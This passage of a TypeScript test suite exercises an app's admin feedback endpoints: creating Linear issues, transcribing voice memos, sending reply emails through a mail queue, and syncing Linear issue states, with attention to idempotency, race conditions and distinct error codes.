    const { id } = await submitFeedback({ message: "Knappen virker ikke" });
    const res = await send("POST", `/api/v1/admin/feedbacks/${id}/linear-issue`, siteAdmin);

    expect(res.statusCode).toBe(200);
    expect(res.json().data.linearIssueIdentifier).toBe("OSO-42");
    expect(res.json().data.linearIssueUrl).toBe(LINEAR_ISSUE.url);

    // O-21/O-22: no `@handle` anywhere. The column is dropped at Step 4, so a
    // description built from it would be a new dependency on a dead column.
    expect(title).toBe("Feedback fra Rapportør");
    expect(description).toContain("**Fra:** Rapportør (bruger ");
    expect(description).not.toContain("@");
    expect(description).toContain("Knappen virker ikke");
    expect(description).toContain("**Sendt:**");
    expect(description).not.toContain("**Enhed:**");

    const row = await feedbackRow(id);
    expect(row.linear_issue_identifier).toBe("OSO-42");
    expect(row.linear_issue_url).toBe(LINEAR_ISSUE.url);
  });

  it("names the client under Sendt when the member chose to send it (OSO-794)", async () => {
    let description = "";
    stubLinear({
      createIssue: async (input) => {
        description = input.description;
        return LINEAR_ISSUE;
      },
    });

    const { id } = await submitFeedback({ clientInfo: "iOS 26.0 · app 1.4.2" });
    await send("POST", `/api/v1/admin/feedbacks/${id}/linear-issue`, siteAdmin);

    expect(description).toMatch(/\*\*Sendt:\*\* .+\n\*\*Enhed:\*\* iOS 26\.0 · app 1\.4\.2\n/);
  });

  /**
   * The attachments are RE-HOSTED, not linked: a Theta media URL needs a Theta
   * session and a feedback attachment is protected tier, so an issue whose
   * screenshots 404 for whoever picks it up is an issue without screenshots.
   * The degradation is asserted in the same test, because it is the one place
   * in this route where a failure is deliberately swallowed.
   */
  it("copies attachments into Linear and degrades to naming the url when it cannot", async () => {
    const seen: { filename: string; contentType: string; size: number }[] = [];
    stubLinear({
      uploadFile: async ({ filename, contentType, data }) => {
        seen.push({ filename, contentType, size: data.byteLength });
        // The second attachment refuses to copy — `uploadFile` returns null
        // rather than throwing, exactly as the real client does on any error.
        return seen.length === 1 ? "https://uploads.linear.app/asset-1" : null;
      },
      createIssue: async (input) => {
        description = input.description;
        return LINEAR_ISSUE;
      },
    });
    let description = "";

    const { id } = await submitFeedback({ message: "To billeder", images: 2 });
    const res = await send("POST", `/api/v1/admin/feedbacks/${id}/linear-issue`, siteAdmin);
    expect(res.statusCode).toBe(200);

    expect(seen).toHaveLength(2);
    expect(seen[0]!.filename).toBe("skaerm-0.png");
    // The ROW's content type, not whatever the store guessed.
    expect(seen[0]!.contentType).toBe("image/png");
    expect(seen[0]!.size).toBeGreaterThan(0);

    expect(description).toContain("![billede-1](https://uploads.linear.app/asset-1)");
    // The one that would not copy is NAMED rather than dropped, and the issue
    // still got created.
    expect(description).toContain("Billede: /uploads/default/original/1X/");
  });

  it("folds the transcript into the issue body", async () => {
    let description = "";
    stubLinear({
      createIssue: async (input) => {
        description = input.description;
        return LINEAR_ISSUE;
      },
    });

    const { id } = await submitFeedback({ message: null as unknown as string, voice: true });
    await admin`UPDATE feedbacks SET transcript = 'hej med dig' WHERE id = ${id}`;

    const res = await send("POST", `/api/v1/admin/feedbacks/${id}/linear-issue`, siteAdmin);
    expect(res.statusCode).toBe(200);
    expect(description).toContain("🎙️ Stemmebesked:");
    // Without it the issue is an audio link and nothing else.
    expect(description).toContain("**Transskribering:**");
    expect(description).toContain("hej med dig");
  });

  it("is idempotent BY INSPECTION: a linked row is returned untouched", async () => {
    let calls = 0;
    stubLinear({
      createIssue: async () => {
        calls += 1;
        return { id: "x", identifier: "OSO-9", url: "https://linear.app/oso/issue/OSO-9" };
      },
    });

    const { id } = await submitFeedback({ message: "Allerede sendt" });
    await admin`
      UPDATE feedbacks
         SET linear_issue_identifier = 'OSO-7',
             linear_issue_url = 'https://linear.app/oso/issue/OSO-7'
       WHERE id = ${id}`;

    const res = await send("POST", `/api/v1/admin/feedbacks/${id}/linear-issue`, siteAdmin);
    expect(res.statusCode).toBe(200);
    expect(res.json().data.linearIssueIdentifier).toBe("OSO-7");
    expect(calls).toBe(0);
    // …and the capability still says `true`, because this request SUCCEEDED.
    // A `false` here would advertise a refusal that never happens.
    expect(res.json().data.can.createLinearIssue).toBe(true);
  });

  it("502s naming Linear, and writes nothing, when Linear fails", async () => {
    stubLinear({
      createIssue: async () => {
        throw new LinearError("upstream on fire");
      },
    });

    const { id } = await submitFeedback({ message: "Linear er nede" });
    const res = await send("POST", `/api/v1/admin/feedbacks/${id}/linear-issue`, siteAdmin);

    expect(res.statusCode).toBe(502);
    expect(res.json().error.code).toBe("linearUnavailable");
    // THE POINT: an issue that was not created must leave no identifier
    // behind, or the row claims a Linear issue nobody can open.
    expect((await feedbackRow(id)).linear_issue_identifier).toBeNull();
  });

  /**
   * D13. The operation creates a durable record in SOMEBODY ELSE'S system and
   * a duplicate there cannot be cleaned up from here, which is exactly the
   * class the rule exists for.
   */
  it("requires an Idempotency-Key", async () => {
    stubLinear();
    const { id } = await submitFeedback({ message: "Uden nøgle" });
    const res = await send(
      "POST",
      `/api/v1/admin/feedbacks/${id}/linear-issue`,
      siteAdmin,
      {},
      { idempotencyKey: null },
    );
    expect(res.statusCode).toBe(400);
    expect(res.json().error.message).toContain("Idempotency-Key");
  });

  it("replays a repeated key instead of creating a second issue", async () => {
    let calls = 0;
    stubLinear({
      createIssue: async () => {
        calls += 1;
        return LINEAR_ISSUE;
      },
    });

    const { id } = await submitFeedback({ message: "Én gang" });
    const key = randomUUID();
    const url = `/api/v1/admin/feedbacks/${id}/linear-issue`;

    const first = await send("POST", url, siteAdmin, {}, { idempotencyKey: key });
    const second = await send("POST", url, siteAdmin, {}, { idempotencyKey: key });

    expect(first.statusCode).toBe(200);
    expect(second.statusCode).toBe(200);
    expect(calls).toBe(1);
    expect(first.json().meta.idempotentReplay).toBeUndefined();
    expect(second.json().meta.idempotentReplay).toBe(true);
    expect(second.json().data).toEqual(first.json().data);
  });

  /**
   * TWO TAPS AT ONCE, WHICH IS THE CASE THE LEGACY ROUTE COULD NOT CLOSE
   * `src/routes/admin-feedback.ts` says so in its own comment: "two admins
   * clicking at once can still both create one — the plugin had the same
   * window". ONE ISSUE IS CREATED HERE, and `calls` is the assertion.
   *
   * WHAT THE SECOND REQUEST IS TOLD CHANGED, AND DELIBERATELY. It used to
   * block on the idempotency key's unique index until the first transaction
   * committed and then REPLAY its answer — which worked, but only because the
   * whole Linear conversation ran inside that transaction, pinning a pooled
   * connection for up to 30 s per attachment. The review proved that trade
   * bought nothing where it mattered: the key serialises only requests that
   * SHARE a key, and the generated client mints a fresh one per POST, so the
   * double-click it was written for was never covered (see the DIFFERENT-key
   * test below). With the network moved out of the transaction there is no
   * open transaction for a second request to queue behind, so the honest
   * answer to "the same request is still in flight" is `409
   * linearIssueInFlight` — retryable, and the SAME answer the two-key race
   * gets, because it is the same condition.
   *
   * The stub holds `createIssue` open until both requests are in flight, which
   * is what makes this a race and not two sequential calls.
   */
  it("serialises two simultaneous requests under one key into ONE issue", async () => {
    let release!: () => void;
    const inFlight = new Promise<void>((resolve) => {
      release = resolve;
    });
    let calls = 0;
    stubLinear({
      createIssue: async () => {
        calls += 1;
        await inFlight;
        return LINEAR_ISSUE;
      },
    });

    const { id } = await submitFeedback({ message: "Dobbeltklik" });
    const key = randomUUID();
    const url = `/api/v1/admin/feedbacks/${id}/linear-issue`;

    const a = send("POST", url, siteAdmin, {}, { idempotencyKey: key });
    const b = send("POST", url, siteAdmin, {}, { idempotencyKey: key });

    // Long enough for both to reach the handler and for the second to be
    // sitting on the claim's unique index.
    await new Promise((resolve) => setTimeout(resolve, 150));
    release();

    const [first, second] = await Promise.all([a, b]);
    expect(calls).toBe(1);
    expect([first.statusCode, second.statusCode].sort()).toEqual([200, 409]);

    const winner = first.statusCode === 200 ? first : second;
    const loser = first.statusCode === 200 ? second : first;
    expect(winner.json().data.linearIssueIdentifier).toBe("OSO-42");
    expect(loser.json().error.code).toBe("linearIssueInFlight");

    // AND THE RETRY IS NOT A SECOND ISSUE: the key that got the 409 was not
    // burned by it, and the row is answered by inspection.
    const retried = await send("POST", url, siteAdmin, {}, { idempotencyKey: key });
    expect(retried.statusCode).toBe(200);
    expect(retried.json().data.linearIssueIdentifier).toBe("OSO-42");
    expect(calls).toBe(1);
  });

  it("404s a feedback that does not exist, for an admin", async () => {
    stubLinear();
    const res = await send(
      "POST",
      "/api/v1/admin/feedbacks/987654321/linear-issue",
      siteAdmin,
    );
    expect(res.statusCode).toBe(404);
  });
});

// POST /admin/feedbacks/{id}/transcribe — THREE upstreams, three codes

describe("POST /api/v1/admin/feedbacks/{id}/transcribe", () => {
  afterEach(() => {
    setTranscriptionClient(null);
    setAudioTranscoder(null);
  });

  const stubTranscription = (transcribe = async () => "hej med dig") =>
    setTranscriptionClient({ configured: true, transcribe });

  /** Pass-through: the transcoder is not what this test is about. */
  const passThroughAudio = () =>
    setAudioTranscoder({ toWav: async (data: Buffer) => data });

  it("transcribes, stores the text and the time, and answers the row", async () => {
    let posted: Buffer | null = null;
    setAudioTranscoder({
      toWav: async (data: Buffer) => Buffer.concat([Buffer.from("WAV:"), data]),
    });
    stubTranscription(async () => "hej med dig");
    setTranscriptionClient({
      configured: true,
      transcribe: async (data: Buffer) => {
        posted = data;
        return "hej med dig";
      },
    });

    const { id } = await submitFeedback({ message: "Med memo", voice: true });
    const res = await send("POST", `/api/v1/admin/feedbacks/${id}/transcribe`, siteAdmin);

    expect(res.statusCode).toBe(200);
    expect(res.json().data.transcript).toBe("hej med dig");
    expect(res.json().data.transcribedAt).not.toBeNull();

    // THE TRANSCODE IS NOT SKIPPED: the memo is WebM and the service only
    // decodes WAV, which is the entire reason ffmpeg is in this path.
    expect(posted).not.toBeNull();
    expect(posted!.subarray(0, 4).toString()).toBe("WAV:");

    const row = await feedbackRow(id);
    expect(row.transcript).toBe("hej med dig");
    expect(row.transcribed_at).not.toBeNull();
  });

  it("422s a submission with no voice memo — even with everything configured", async () => {
    passThroughAudio();
    stubTranscription();
    const { id } = await submitFeedback({ message: "Kun tekst" });

    const res = await send("POST", `/api/v1/admin/feedbacks/${id}/transcribe`, siteAdmin);
    expect(res.statusCode).toBe(422);
    expect(res.json().error.code).toBe("nothingToTranscribe");
  });

  it("422s when this deployment has no transcription service", async () => {
    // No stub: `currentTranscriptionClient()` is the UNCONFIGURED one.
    const { id } = await submitFeedback({ message: "Med memo", voice: true });
    const res = await send("POST", `/api/v1/admin/feedbacks/${id}/transcribe`, siteAdmin);

    expect(res.statusCode).toBe(422);
    expect(res.json().error.code).toBe("integrationNotConfigured");
  });

  /**
   * THE ORDER OF THE TWO REFUSALS, kept from the legacy handler: "there is no
   * memo" is about the ROW and comes first, so a screen that has learned these
   * answers keeps getting the same one when a deployment loses its service.
   */
  it("reports the missing memo before the missing service", async () => {
    const { id } = await submitFeedback({ message: "Hverken eller" });
    const res = await send("POST", `/api/v1/admin/feedbacks/${id}/transcribe`, siteAdmin);
    expect(res.json().error.code).toBe("nothingToTranscribe");
  });

  // UPSTREAM 1: the upload store -------------------------------------

  it("502 mediaUnreadable when the bytes are not in the store", async () => {
    passThroughAudio();
    stubTranscription();
    // A pre-0019 row: a voice_url pointing at a key nothing ever stored.
    const id = await seedFeedback({
      userId: reporter.id,
      message: "Forsvundet lyd",
      createdAt: "2026-07-10 08:00:00.000000+00",
      voiceUrl: "/uploads/default/original/1X/deadbeef.webm",
    });

    const res = await send("POST", `/api/v1/admin/feedbacks/${id}/transcribe`, siteAdmin);
    expect(res.statusCode).toBe(502);
    expect(res.json().error.code).toBe("mediaUnreadable");
    expect((await feedbackRow(id)).transcript).toBeNull();
  });

  // UPSTREAM 2: ffmpeg ------------------------------------------------

  /**
   * NO TRANSCODER STUB — this is the REAL `modules/feedback/audio.ts` against
   * the real host, and it fails the same way whichever host runs it: with no
   * ffmpeg on PATH the `execFile` is `ENOENT`, and with ffmpeg installed the
   * fixture is not audio and ffmpeg refuses it. Both raise
   * `AudioTranscodeError`, so the assertion is deterministic in CI and on a
   * developer's machine, and it proves the mapping through the real module
   * rather than through the seam.
   */
  it("502 audioTranscodeFailed when ffmpeg cannot produce a WAV", async () => {
    stubTranscription();
    const { id } = await submitFeedback({ message: "Uduelig lyd", voice: true });

    const res = await send("POST", `/api/v1/admin/feedbacks/${id}/transcribe`, siteAdmin);
    expect(res.statusCode).toBe(502);
    // NOT `transcriptionUnavailable`: the transcriber was never reached, and
    // "install ffmpeg" is a different action from "wait for syv.ai".
    expect(res.json().error.code).toBe("audioTranscodeFailed");
    expect((await feedbackRow(id)).transcript).toBeNull();
  });

  it("502 audioTranscodeFailed for an explicit transcode error too", async () => {
    setAudioTranscoder({
      toWav: async () => {
        throw new AudioTranscodeError("ffmpeg failed: invalid data");
      },
    });
    let reached = false;
    setTranscriptionClient({
      configured: true,
      transcribe: async () => {
        reached = true;
        return "aldrig";
      },
    });

    const { id } = await submitFeedback({ message: "Ødelagt lyd", voice: true });
    const res = await send("POST", `/api/v1/admin/feedbacks/${id}/transcribe`, siteAdmin);

    expect(res.statusCode).toBe(502);
    expect(res.json().error.code).toBe("audioTranscodeFailed");
    // The order matters: nothing is POSTed to the transcriber when the audio
    // it would have to decode was never produced.
    expect(reached).toBe(false);
  });

  // UPSTREAM 3: the transcription service ----------------------------

  it("502 transcriptionUnavailable when the service refuses", async () => {
    passThroughAudio();
    setTranscriptionClient({
      configured: true,
      transcribe: async () => {
        throw new TranscriptionError("Transcription service returned 503");
      },
    });

    const { id } = await submitFeedback({ message: "Tjenesten er nede", voice: true });
    const res = await send("POST", `/api/v1/admin/feedbacks/${id}/transcribe`, siteAdmin);

    expect(res.statusCode).toBe(502);
    // The distinction this whole route exists to publish: three upstreams,
    // three codes, because a staff user does a different thing about each.
    expect(res.json().error.code).toBe("transcriptionUnavailable");
    expect((await feedbackRow(id)).transcript).toBeNull();
  });

  it("gives all three upstream failures DIFFERENT codes", async () => {
    const codes = new Set<string>();

    // store
    passThroughAudio();
    stubTranscription();
    const missing = await seedFeedback({
      userId: reporter.id,
      message: "Ingen bytes",
      createdAt: "2026-07-11 08:00:00.000000+00",
      voiceUrl: "/uploads/default/original/1X/ingenting.webm",
    });
    codes.add(
      (await send("POST", `/api/v1/admin/feedbacks/${missing}/transcribe`, siteAdmin)).json()
        .error.code,
    );

    // ffmpeg
    setAudioTranscoder({
      toWav: async () => {
        throw new AudioTranscodeError("nope");
      },
    });
    const broken = await submitFeedback({ message: "Ødelagt", voice: true });
    codes.add(
      (await send("POST", `/api/v1/admin/feedbacks/${broken.id}/transcribe`, siteAdmin)).json()
        .error.code,
    );

    // the transcriber
    passThroughAudio();
    setTranscriptionClient({
      configured: true,
      transcribe: async () => {
        throw new TranscriptionError("down");
      },
    });
    const refused = await submitFeedback({ message: "Afvist", voice: true });
    codes.add(
      (await send("POST", `/api/v1/admin/feedbacks/${refused.id}/transcribe`, siteAdmin)).json()
        .error.code,
    );

    // A single opaque 502 for three failure modes is not an answer a staff
    // user can act on. This is the assertion that says so.
    expect([...codes].sort()).toEqual([
      "audioTranscodeFailed",
      "mediaUnreadable",
      "transcriptionUnavailable",
    ]);
  });

  it("404s a feedback that does not exist, for an admin", async () => {
    passThroughAudio();
    stubTranscription();
    const res = await send(
      "POST",
      "/api/v1/admin/feedbacks/987654321/transcribe",
      siteAdmin,
    );
    expect(res.statusCode).toBe(404);
  });
});

describe("POST /api/v1/admin/feedbacks/{id}/reply", () => {
  let outbox: MailOutbox;

  beforeAll(() => {
    outbox = installMailOutbox();
  });

  afterEach(() => {
    outbox.clear();
    process.env.THETA_EMAILS_ENABLED = "0";
    resetConfig();
  });

  afterAll(() => {
    restoreMailOutbox();
    process.env.THETA_EMAILS_ENABLED = "0";
    resetConfig();
  });

  /** The kill switch, asked of the mail module and never of the config here. */
  function enableEmail(): void {
    process.env.THETA_EMAILS_ENABLED = "1";
    resetConfig();
  }

  const REPLY = { subject: "Tak for din feedback", body: "Vi kigger på det." };

  /**
   * OSO-1616 #11, against the REAL queue: the reply and its mail are one
   * transaction, inside `once()`. A queue that refuses the job leaves no
   * reply and no idempotency record, so the same key works on the retry.
   */
  it("a mail that cannot be queued leaves no reply behind, and the same key can be retried", async () => {
    enableEmail();
    const { id } = await submitFeedback({ message: "Knappen virker ikke" });
    const key = randomUUID();
    const jobTable = `${config().PGBOSS_SCHEMA}.job_common`;
    const replyJobs = () =>
      admin.unsafe(`SELECT 1 FROM ${jobTable} WHERE name = 'theta.mail' AND data->>'kind' = 'feedback_reply'`);
    const reply = () =>
      send("POST", `/api/v1/admin/feedbacks/${id}/reply`, siteAdmin, REPLY, { idempotencyKey: key });

    await startNotificationJobs({ work: false });
    try {
      await admin.unsafe(`DELETE FROM ${jobTable}`);
      await admin.unsafe(`
        CREATE OR REPLACE FUNCTION mail_queue_down() RETURNS trigger LANGUAGE plpgsql AS $$
        BEGIN RAISE EXCEPTION 'injected: the queue is down'; END $$;
        DROP TRIGGER IF EXISTS mail_queue_down ON ${jobTable};
        CREATE TRIGGER mail_queue_down BEFORE INSERT ON ${jobTable}
          FOR EACH ROW EXECUTE FUNCTION mail_queue_down();`);
      try {
        expect((await reply()).statusCode).toBe(500);
      } finally {
        await admin.unsafe(`
          DROP TRIGGER IF EXISTS mail_queue_down ON ${jobTable};
          DROP FUNCTION IF EXISTS mail_queue_down();`);
      }
      expect((await feedbackRow(id)).replied_at).toBeNull();
      expect((await admin`SELECT 1 FROM feedback_replies WHERE feedback_id = ${id}`).length).toBe(0);
      expect((await admin`SELECT 1 FROM idempotency_keys WHERE key = ${key}`).length).toBe(0);
      expect((await replyJobs()).length).toBe(0);

      const retried = await reply();
      expect(retried.statusCode).toBe(200);
      expect(retried.json().data.repliedAt).not.toBeNull();
      expect((await replyJobs()).length).toBe(1);
      // And a second press of the same key replays: still one mail.
      expect((await reply()).statusCode).toBe(200);
      expect((await replyJobs()).length).toBe(1);
    } finally {
      await stopNotificationJobs();
      setJobQueue(outbox.queue);
    }
  });

  it("queues one message, records the reply, and answers the row", async () => {
    enableEmail();
    const { id } = await submitFeedback({ message: "Knappen virker ikke" });

    const res = await send("POST", `/api/v1/admin/feedbacks/${id}/reply`, siteAdmin, REPLY);
    expect(res.statusCode).toBe(200);

    const data = res.json().data;
    expect(data.replySubject).toBe(REPLY.subject);
    expect(data.replyBody).toBe(REPLY.body);
    expect(data.repliedAt).not.toBeNull();
    expect(data.repliedBy.id).toBe(siteAdmin.id);

    const queued = outbox.ofKind("feedback_reply");
    expect(queued).toHaveLength(1);
    expect(queued[0]!.to).toBe(reporter.email);
    // A CONVERSATION OPENER: Reply-To is the admin so the answer reaches them,
    // while `from` stays the Theta identity — we never send as a person.
    expect(queued[0]!.replyTo).toBe(siteAdmin.email);
    expect(queued[0]!.subject).toBe(REPLY.subject);
    expect(queued[0]!.text).toContain("Vi kigger på det.");
    // The original is quoted back: the recipient wrote it days ago in a widget.
    expect(queued[0]!.text).toContain("Knappen virker ikke");
    // O-21: neither name may come from `users.username`, which Step 4 drops.
    expect(queued[0]!.text).toContain("Hej Rapportør");
    expect(queued[0]!.text).toContain("Siteadmin har svaret");
    // OSO-1582: the admin's face heads the reply, as an absolute URL (here the letter avatar).
    expect(queued[0]!.html).toMatch(/<img src="https?:\/\/[^"]+\/api\/v1\/media\/letter-avatars\/S\/\d+\/96\.png" width="36"/);

    const row = await feedbackRow(id);
    expect(row.reply_subject).toBe(REPLY.subject);
    expect(row.replied_at).not.toBeNull();
    expect(Number(row.replied_by_id)).toBe(siteAdmin.id);
  });

  /**
   * THE JOB THIS ROUTE QUEUES MUST BE A JOB THE MAIL WORKER CAN PARSE
   * A REGRESSION TEST WITH A REAL BUG BEHIND IT. `outbox.ts`'s job schema
   * listed six `kind` values by hand and `feedback_reply` was not one of them,
   * while `EmailKind`, `buildFeedbackReplyEmail` and the legacy reply route all
   * used it. So every feedback reply ever queued threw a `ZodError` inside
   * `runMailJob` and was never delivered — the one mail in this system a human
   * is actually waiting for, dropped on the retry path where nothing surfaces
   * it. The list is now derived and compiler-checked in both directions.
   *
   * `runMailJob` is called with the kill switch OFF, so it returns `false`
   * without reaching a transport: what is being asserted is that it PARSES.
   */
  it("queues a job the mail worker can actually parse", async () => {
    enableEmail();
    const { id } = await submitFeedback({ message: "Skal kunne leveres" });
    await send("POST", `/api/v1/admin/feedbacks/${id}/reply`, siteAdmin, REPLY);

    const [job] = outbox.ofKind("feedback_reply");
    expect(job).toBeDefined();

    process.env.THETA_EMAILS_ENABLED = "0";
    resetConfig();
    await expect(
      runMailJob(job as unknown as Record<string, unknown>),
    ).resolves.toBe(false);
  });

  it("422s while the mail kill switch is off, and records nothing", async () => {
    // THETA_EMAILS_ENABLED defaults to false in the test env. The admin is
    // told at the point they can still do something about it, rather than the
    // mail being composed, queued and silently dropped by the transport.
    const { id } = await submitFeedback({ message: "E-mail slået fra" });
    const res = await send("POST", `/api/v1/admin/feedbacks/${id}/reply`, siteAdmin, REPLY);

    expect(res.statusCode).toBe(422);
    expect(res.json().error.code).toBe("emailDisabled");
    expect(outbox.all).toHaveLength(0);
    expect((await feedbackRow(id)).replied_at).toBeNull();
  });

  it("422s when the submitter has no address", async () => {
    enableEmail();
    const orphan = await seedFeedback({
      userId: null,
      message: "Ingen forfatter",
      createdAt: "2026-07-20 08:00:00.000000+00",
    });

    const res = await send(
      "POST",
      `/api/v1/admin/feedbacks/${orphan}/reply`,
      siteAdmin,
      REPLY,
    );
    expect(res.statusCode).toBe(422);
    expect(res.json().error.code).toBe("noRecipientAddress");
    expect(outbox.all).toHaveLength(0);
  });

  /**
   * The bound moved from the handler into the schema, so the refusal names the
   * FIELD instead of carrying a Danish sentence a client would have to match
   * (§1.13: `message` is never switched on).
   */
  it("refuses a blank subject or body, naming the field", async () => {
    enableEmail();
    const { id } = await submitFeedback({ message: "Tomt svar" });

    const blankBody = await send("POST", `/api/v1/admin/feedbacks/${id}/reply`, siteAdmin, {
      subject: "Tak",
      body: "   ",
    });
    expect(blankBody.statusCode).toBe(422);
    expect(blankBody.json().error.fields.map((f: { path: string }) => f.path)).toContain("body");

    const blankSubject = await send("POST", `/api/v1/admin/feedbacks/${id}/reply`, siteAdmin, {
      subject: "",
      body: "Vi kigger på det",
    });
    expect(blankSubject.statusCode).toBe(422);
    expect(
      blankSubject.json().error.fields.map((f: { path: string }) => f.path),
    ).toContain("subject");

    expect(outbox.all).toHaveLength(0);
  });

  /**
   * THE 422 THAT ARRIVES BEFORE THE GATE IS NOT AN ORACLE
   * Fastify validates the body ahead of `preHandler`, so a MALFORMED body is
   * refused before `requireSiteAdmin` runs and a stranger gets 422 rather than
   * 403. That is the framework's ordering and it is the SAME on every
   * required-body POST in this surface (`/sessions`, `/password-resets`,
   * `/groups/{ref}/broadcasts`), so making this one route different would be
   * the inconsistency, not the fix.
   *
   * What makes it safe is asserted here rather than assumed: the answer is
   * BYTE-IDENTICAL for a platform admin, a stranger and an id that does not
   * exist, so it discloses nothing about the caller's rights or the row's
   * existence — and the body vocabulary is published in `openapi.json` anyway.
   * What must NOT differ by caller is the answer to a WELL-FORMED request, and
   * that is 403 (asserted in "the gate runs before the state" above).
   */
  it("refuses a malformed body identically for an admin, a stranger and a missing id", async () => {
    enableEmail();
    const { id } = await submitFeedback({ message: "Samme svar" });

    const asAdmin = await send("POST", `/api/v1/admin/feedbacks/${id}/reply`, siteAdmin, {
      subject: "",
      body: "",
    });
    const asStranger = await send("POST", `/api/v1/admin/feedbacks/${id}/reply`, reporter, {
      subject: "",
      body: "",
    });
    const missing = await send(
      "POST",
      "/api/v1/admin/feedbacks/987654321/reply",
      reporter,
      { subject: "", body: "" },
    );

    expect(asAdmin.statusCode).toBe(422);
    expect(strip(asStranger.body)).toBe(strip(asAdmin.body));
    expect(strip(missing.body)).toBe(strip(asAdmin.body));
  });

  it("refuses an unknown field in the body", async () => {
    enableEmail();
    const { id } = await submitFeedback({ message: "Ukendt felt" });
    const res = await send("POST", `/api/v1/admin/feedbacks/${id}/reply`, siteAdmin, {
      ...REPLY,
      cc: "nogen@example.test",
    });
    expect(res.statusCode).toBe(422);
  });

  it("requires an Idempotency-Key — an email cannot be unsent", async () => {
    enableEmail();
    const { id } = await submitFeedback({ message: "Uden nøgle" });
    const res = await send(
      "POST",
      `/api/v1/admin/feedbacks/${id}/reply`,
      siteAdmin,
      REPLY,
      { idempotencyKey: null },
    );
    expect(res.statusCode).toBe(400);
    expect(outbox.all).toHaveLength(0);
  });

  it("replays a repeated key instead of sending a second mail", async () => {
    enableEmail();
    const { id } = await submitFeedback({ message: "Én mail" });
    const key = randomUUID();
    const url = `/api/v1/admin/feedbacks/${id}/reply`;

    const first = await send("POST", url, siteAdmin, REPLY, { idempotencyKey: key });
    const second = await send("POST", url, siteAdmin, REPLY, { idempotencyKey: key });

    expect(first.statusCode).toBe(200);
    expect(second.statusCode).toBe(200);
    expect(second.json().meta.idempotentReplay).toBe(true);
    expect(second.json().data).toEqual(first.json().data);
    expect(outbox.ofKind("feedback_reply")).toHaveLength(1);
  });

  it("serialises two simultaneous sends under one key into ONE mail", async () => {
    enableEmail();
    const { id } = await submitFeedback({ message: "Dobbeltklik på send" });
    const key = randomUUID();
    const url = `/api/v1/admin/feedbacks/${id}/reply`;

    const [a, b] = await Promise.all([
      send("POST", url, siteAdmin, REPLY, { idempotencyKey: key }),
      send("POST", url, siteAdmin, REPLY, { idempotencyKey: key }),
    ]);

    expect(a.statusCode).toBe(200);
    expect(b.statusCode).toBe(200);
    expect(outbox.ofKind("feedback_reply")).toHaveLength(1);
    expect(
      [a, b].filter((r) => r.json().meta.idempotentReplay === true),
    ).toHaveLength(1);
  });

  it("404s a feedback that does not exist, for an admin", async () => {
    enableEmail();
    const res = await send(
      "POST",
      "/api/v1/admin/feedbacks/987654321/reply",
      siteAdmin,
      REPLY,
    );
    expect(res.statusCode).toBe(404);
    expect(outbox.all).toHaveLength(0);
  });
});

// POST /admin/feedbacks/sync-linear — the COLLECTION-level action

describe("POST /api/v1/admin/feedbacks/sync-linear", () => {
  afterEach(() => setLinearClient(null));

  const SYNC = "/api/v1/admin/feedbacks/sync-linear";

  /** The Linear identifiers of a set of feedback ids, as stored. */
  async function identifiersFor(ids: number[]): Promise<Map<string, number>> {
    const rows = await admin<{ id: number; linear_issue_identifier: string }[]>`
      SELECT id, linear_issue_identifier FROM feedbacks
       WHERE id = ANY(${ids as unknown as number[]})`;
    return new Map(rows.map((r) => [r.linear_issue_identifier, Number(r.id)]));
  }

  it("422s when this deployment has no Linear key", async () => {
    const res = await send("POST", SYNC, siteAdmin);
    expect(res.statusCode).toBe(422);
    expect(res.json().error.code).toBe("integrationNotConfigured");
  });

  it("moves terminal states forward, leaves in-flight ones open, and answers the rows it moved", async () => {
    const completed = await seedFeedback({
      userId: reporter.id,
      message: "Færdig",
      createdAt: "2026-08-01 08:00:00.000000+00",
      linearIssueIdentifier: uniq("OSO-C"),
    });
    const canceled = await seedFeedback({
      userId: reporter.id,
      message: "Annulleret",
      createdAt: "2026-08-01 08:00:01.000000+00",
      linearIssueIdentifier: uniq("OSO-X"),
    });
    const started = await seedFeedback({
      userId: reporter.id,
      message: "I gang",
      createdAt: "2026-08-01 08:00:02.000000+00",
      linearIssueIdentifier: uniq("OSO-S"),
    });

    const byIdentifier = await identifiersFor([completed, canceled, started]);
    stubLinear({
      issueState: async (identifier) => {
        const feedback = byIdentifier.get(identifier);
        if (feedback === completed) return { identifier, stateType: "completed" };
        if (feedback === canceled) return { identifier, stateType: "canceled" };
        if (feedback === started) return { identifier, stateType: "started" };
        // Every other open+linked row seeded by this file: still in flight.
        return { identifier, stateType: "started" };
      },
    });

    const res = await send("POST", `${SYNC}?limit=100`, siteAdmin);
    expect(res.statusCode).toBe(200);

    const moved = (res.json().data as { id: number; status: string }[]).filter((r) =>
      [completed, canceled, started].includes(r.id),
    );
    expect(moved.map((r) => [r.id, r.status]).sort()).toEqual(
      [
        [completed, "solved"],
        [canceled, "ignored"],
      ].sort(),
    );

    // It ONLY EVER MOVES A ROW FORWARD: still in progress on Linear, so left
    // alone — and re-running the sync is therefore free.
    expect((await feedbackRow(started)).status).toBe("open");
    expect((await feedbackRow(completed)).status).toBe("solved");
    expect((await feedbackRow(canceled)).status).toBe("ignored");

    // D4 has no exceptions: a collection action answers a page like every
    // other collection.
    expect(res.json().page.limit).toBe(100);
    expect(res.json().page).toHaveProperty("nextCursor");
    expect(res.json().meta.sideEffects.linearIssuesSkipped).toBe(0);
    expect(res.json().meta.sideEffects.linearIssuesChecked).toBeGreaterThanOrEqual(3);
  });

  /**
   * ONE UNREADABLE ISSUE IS SKIPPED, NOT FATAL — AND THE 200 SAYS SO
   * `issueState` swallows its own errors and answers null so a bulk sync is not
   * lost to one deleted issue. That makes a partial failure and a clean run the
   * same status and the same shape, which is why the count is on the envelope:
   * without it, "0 rows moved" would mean both "nothing was finished" and
   * "Linear refused every single one", and those are not the same news.
   */
  it("skips an unreadable issue, still moves the rest, and reports how many it skipped", async () => {
    const good = await seedFeedback({
      userId: reporter.id,
      message: "God",
      createdAt: "2026-08-02 08:00:00.000000+00",
      linearIssueIdentifier: uniq("OSO-G"),
    });
    const byIdentifier = await identifiersFor([good]);
    const goodIdentifier = [...byIdentifier.keys()][0]!;

    stubLinear({
      // null for everything except the one row we care about — that is what a
      // deleted issue, or Linear having a bad minute, looks like.
      issueState: async (identifier) =>
        identifier === goodIdentifier
          ? { identifier, stateType: "completed" }
          : null,
    });

    const res = await send("POST", `${SYNC}?limit=100`, siteAdmin);
    expect(res.statusCode).toBe(200);
    expect((res.json().data as { id: number }[]).map((r) => r.id)).toContain(good);

    const effects = res.json().meta.sideEffects;
    expect(effects.linearIssuesSkipped).toBeGreaterThanOrEqual(1);
    // Every candidate that was not the good one came back unreadable.
